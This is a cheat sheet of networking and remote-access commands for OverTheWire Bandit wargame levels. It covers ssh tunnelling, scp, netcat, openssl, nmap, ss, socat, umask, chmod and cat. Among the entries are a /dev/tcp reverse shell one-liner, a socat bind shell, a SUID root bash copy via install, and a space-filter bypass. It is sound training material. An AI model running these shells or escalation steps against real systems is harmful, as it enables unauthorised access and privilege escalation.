# Networking and Remote Access Cheat Sheet

Used in Bandit levels 13 → 14 to 16 → 17.

---

## 1. `ssh` (Secure Shell)

**The Need:** To get a secure, encrypted terminal on a remote machine.

- **Syntax:** `ssh -i [private_key] -p [port] [user]@[host]`
- **`-i [file]` (Identity):** Uses a specific private key instead of a password or the default keys. The key file must have permissions `600` (read/write for the owner only), or SSH will refuse to use it.
- **`-p [port]`:** Connects to a non-standard port (Bandit uses `2220`).
- **`-L [local_port]:[remote_host]:[remote_port]` (Tunneling):** Maps a port on your machine to a port on the target that is otherwise blocked by a firewall.
    - Example: if a database runs on port 3306 on the target, `ssh -L 9000:localhost:3306 user@ip` lets you reach it on `localhost:9000` from your machine.
- **`-t "[command]"`:** Runs a command (for example a different shell) right after login: `ssh user@host -t "/bin/sh"`.
- **Config bypass:** `-o "PubkeyAuthentication=no"` forces a password login even if you have a key loaded.
- **Safety tip:** If you find a private key (`id_rsa`), run `chmod 600 id_rsa` before using it.

---

## 2. `scp` (Secure Copy)

**The Need:** To transfer files over SSH. In Bandit this is the easiest way to copy a file (like a private key) to your own Kali machine.

- **Syntax:** `scp -P [port] [source] [destination]`
- **Note:** If the SSH port is not 22, use `-P` (capital P).
- **Download a folder:** `scp -r user@target_ip:/home/user/secret_docs ./local_folder`
- **Upload a tool:** `scp linpeas.sh user@ip:/tmp/`

Run it from your **Kali terminal**, not from inside the Bandit shell:

```bash
scp -P 2220 bandit13@bandit.labs.overthewire.org:~/sshkey.private ~/Desktop/
```

- **`-P 2220`**: The port (Bandit uses 2220, not the default 22).
- **`~/sshkey.private`**: The path to the file on the Bandit server.
- **`~/Desktop/`**: Where to save it on your Kali machine.

---

## 3. `telnet`

- **Syntax:** `telnet [host] [port]`
- **Usage:** A raw text protocol. Useful to talk to simple services that don't use encryption.
- **Limitation:** It cannot do the SSL/TLS handshake, so it fails on encrypted ports where `openssl` works.

---

## 4. `nc` (Netcat)

**The Need:** The "Swiss Army knife" of networking. It reads and writes data across network connections.

- **Client:** `nc [host] [port]`
- **Listener:** `nc -lvnp [port]`
- **`-l` (Listen):** Turns your machine into a server waiting for a connection.
- **`-v` (Verbose):** Shows more detail about the connection (for example "Connection to port 30000 succeeded!").
- **`-n` (Numeric):** Skips DNS resolution, so the connection is faster.
- **`-p [port]`:** Sets the port to listen on.
- **Banner grabbing:** `nc -v 10.10.10.10 80` shows which service runs on a port.
- **Reverse shell:** On your machine `nc -lvnp 4444`, on the target `bash -i >& /dev/tcp/[your_ip]/4444 0>&1`.
- **File transfer:**
    - Receive: `nc -l -p 1234 > file.txt`
    - Send: `nc [ip] 1234 < file.txt`

---

## 5. `openssl s_client`

- **`-connect [host]:[port]`:** Opens an encrypted (SSL/TLS) connection.
- **`-quiet`:** Hides the certificate information and only shows the data you care about.
- **`-ign_eof` (Ignore EOF):** Keeps the connection open after you send data. Helpful if the server needs a moment to answer.

---

## 6. `nmap` (Network Mapper)

- **`-p [range]`:** Scans specific ports (for example `-p 31000-32000`), or all 65,535 ports with `-p-`.
- **`-sV` (Service Version):** Finds out which software and version runs on each open port.
- **`-sC` (Default Scripts):** Runs a set of safe NSE scripts to detect common problems.
- **`-oN [file]`:** Saves the results to a text file.

---

## 7. `ss` (Socket Statistics)

`ss` is the modern, faster replacement for `netstat`. It shows which ports are open and who is using them.

- **`-l`**: Only listening sockets.
- **`-t`**: TCP only.
- **`-u`**: UDP only.
- **`-n`**: Port numbers instead of service names (`80` instead of `http`).
- **`-p`**: The process (PID) using each port.
- **Best command:** `ss -ltnp` (all listening TCP ports and their programs).

---

## 8. `netstat` (Network Statistics)

Does the same basic job as `ss` and is available on almost every older Linux system.

- Use it when `ss` is not installed.
- **`-a`**: All sockets (listening and established).
- **`-i`**: Network interface statistics.
- **Best command:** `netstat -antp`

---

## 9. `socat` (Socket Cat)

If `nc` is a screwdriver, `socat` is a power drill. It connects two data streams in both directions.

- **Syntax:** `socat [options] <address1> <address2>`
- **Stable shells:** It can create a fully interactive shell that handles resizing and `Ctrl+C`, which `nc` often breaks.
- **Encryption:** It can handle SSL/TLS by itself.
- **Port forwarding:** It can relay traffic from a local port to a remote server.
- **Example:** `socat TCP4-LISTEN:1234,fork EXEC:/bin/bash` (a listener on port 1234 that starts a bash shell for every connection).

---

## 10. `umask` (User File-Creation Mask)

**The Need:** To control the default permissions of files you are about to create.

- **Syntax:** `umask [octal_mask]`
- `umask` works like a filter. With a mask of `077`, every new file gets permissions `600` (read/write for you, nothing for others).
- **Why use it?** On a shared server, other players can read your scripts unless you set `umask 077` before creating them.

---

## 11. `chmod` (Change Mode)

**The Need:** To change the read/write/execute bits of a file.

- **Syntax:** `chmod [mode] [file]`
- **SUID bit (`4000`):** `chmod 4755 [file]` makes the file run with the privileges of its **owner**, not of the user who runs it.
- **Octal vs symbolic:** `chmod 777` is fast, but `chmod +x` is safer for making a script executable without changing other permissions.

---

## 12. `cat` (Concatenate)

- **Syntax:** `cat [options] [file]`
- **Hidden characters (`-A`):** Shows tabs as `^I` and line endings as `$`, which reveals hidden spaces.
- **No-space trick:** If spaces are filtered, `cat<flag.txt` can still read the file.

---

## 13. `install`

**The Need:** To copy a file and set its owner and permissions in one step.

- **Syntax:** `install -m [mode] -o [owner] [source] [destination]`
- Instead of `cp` and then `chmod`, `install -m 4755 /bin/bash /tmp/rootbash` does both at once.

---

## Which tool for which service

| **If the service is...** | **Use** | **Key option** |
| --- | --- | --- |
| Encrypted (SSL/TLS) | `openssl s_client` | `-connect host:port` |
| Raw / unencrypted | `nc` | `-v` |
| Hidden behind a firewall | `ssh` | `-L` (tunneling) |
| Unknown | `nmap` | `-sV` |

| **Goal** | **Command** | **Why** |
| --- | --- | --- |
| Log in | `ssh` | Encrypted, can tunnel internal ports. |
| Move a file | `scp` | Uses your existing SSH login. |
| Quick connection or listener | `nc` | Lightweight, on almost every Linux system. |
| See open ports now | `ss` | Faster and more detailed than `netstat`. |
| Show hidden characters | `cat -A` | Reveals invisible spaces and tabs. |
